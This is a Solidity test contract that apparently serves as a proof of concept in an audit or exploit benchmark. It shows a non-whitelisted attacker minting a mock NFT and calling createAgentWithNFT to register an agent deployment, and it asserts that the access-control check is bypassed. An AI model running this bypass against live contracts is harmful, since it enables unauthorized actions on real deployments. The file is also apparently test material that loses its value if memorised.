// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xA11CE);
        uint256 tokenId = 1;
        bytes32 projectId = keccak256("attacker-nft-project");

        MockERC721 nft = new MockERC721();
        nft.mint(attacker, tokenId);
        blueprint.setNFTContractAddress(address(nft));

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        _assertWhitelistPathReverts(attacker, tokenId);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId,
            "base64Proposal",
            address(0),
            "https://server.example",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);

        assertTrue(ok, "bypass failed");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should still not be whitelisted");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request recorded");

        (, , bytes32[] memory deploymentIds) = blueprint.getProjectInfo(projectId);
        assertEq(deploymentIds.length, 1, "agent deployment not recorded");
    }

    function _assertWhitelistPathReverts(address attacker, uint256 tokenId) private {
        bytes32 otherProjectId = keccak256("whitelist-path-project");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            otherProjectId,
            "base64Proposal",
            address(0),
            "https://server.example",
            tokenId
        );

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(data);
        assertFalse(ok, "whitelist path should revert for non-whitelisted user");
    }
}
